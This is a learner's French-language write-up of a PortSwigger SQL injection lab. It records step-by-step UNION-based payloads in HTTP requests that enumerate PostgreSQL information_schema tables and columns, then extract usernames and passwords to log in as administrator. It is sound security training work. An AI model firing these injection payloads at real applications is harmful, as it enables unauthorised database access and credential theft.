---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: practitioner
difficulte: practitioner
statut: termine
aide: Hint + solution pour la fin
date: 2026-11-29
tags:
  - type/writeup
  - portswigger
---
# listing the database contents on non-Oracle databases

> [!question] Objectif du lab
> <!-- colle l'énoncé du lab -->
> This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response so you can use a UNION attack to retrieve data from other tables
> The application has a login function, and the database contains a table that holds usernames and passwords. You need to determine the name of this table and the columns it contains, then retrieve the contents of the table to obtain the username and password of all users.
> To solve the lab, log in as the `administrator` user.
> 

## 1. Analyse
- **Fonctionnalité ciblée** : Category filter, utiliser une SQLI pour retrouver les différentes tables de la bdd et extraire le password admin
- **Point d'entrée / paramètre** : product category filter avec une UNION Attaque 
- **Hypothèse** : 

## 2. Démarche
<!-- requêtes Burp clés, ce que tu as testé, ce qui n'a PAS marché et pourquoi -->
Déduire le nombre de colonne :
```http
GET /filter?category=Gifts'UNION SELECT Null, Null--
```
Determiner la colonne qui accepte les string : 
```http
GET /filter?category=Gifts'UNION SELECT 'abc', Null-- 
```
Cette requêtes marche on peut en déduire que la première colonne accepte les strings on va quand même essayer avec l'autre. ça marche aussi donc les 2 renvoie des strings.
Je décide de tester cette requête : 
```http
GET /filter?category=Gifts'UNION SELECT Null, * FROM information_schema.tables -- 
```
Erreur 500, je pense que le `*` n'est pas accepter.

Je vais alors tester `table_name` (noms du champ renvoyer qu'on peut voir dans le cours [[SQL injection#Lister le contenue d'une BDD]])

```http
GET /filter?category=Gifts'UNION SELECT Null, table_name FROM information_schema.tables -- HTTP/2
```
Bingo ça me renvoie une 200

![[Pasted image 20261129192124.png]]

On est donc sur une base PostgresQL je ne vois pas de table admin a proprement parler je vais aller chercher a quoi corresponde chaque table(merci google) https://www.postgresql.org/docs/current/information-schema.html. La doc est très bien et indique tout ce qu'on peut trouver avec information_schema mais pas ce qu'on cherche je vais donc voir les colonnes de chaque table. 

Enfaite la capture d'écran ci-dessus est fausse, dans burpsuite j'utiliser l'onglet render de la Response mais ça n'affiche pas toutes la page vaut mieux utiliser le pretty ou le raw 
Du coup il y a d'autre table et on trouve notamment la table : users_rjaxnp

On cherche donc les colonnes
```http
GET /filter?category=Gifts'UNION SELECT Null, column_name FROM information_schema.columns WHERE table_name='users_rjaxnp' -- HTTP/2
```
et on tombe sur : 

![[Pasted image 20261129194341.png]]

Ce sont 2 colonne on a plus que a générer la requête SQL qui nous permet de lire ces 2 colonnes :

```http
GET /filter?category=Pets'UNION SELECT username_ndmspa, password_nwawzv FROM users_fsbnlg -- 
```
Résultat
![[Pasted image 20261129210007.png]]
## 3. Payload / exploit final
```http 
GET /filter?category=Gifts'UNION SELECT Null, column_name FROM information_schema.columns WHERE table_name='users_rjaxnp' -- HTTP/2
```

```http
GET /filter?category=Pets'UNION SELECT username_ndmspa, password_nwawzv FROM users_fsbnlg -- 
```

## 4. Pourquoi ça marche
Les entrer utilisateur ne sont pas filtrer sur le fdiltre de catégorie et le SQL est directement executé

## 5. Ce que j'ai appris
- Quand on trouve une colonne il faut après la chercher dans une requête SQL basique
- Sur burp l'onglert render n'est vraiment pas bon il vaut mierux utiliser la version brute

- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

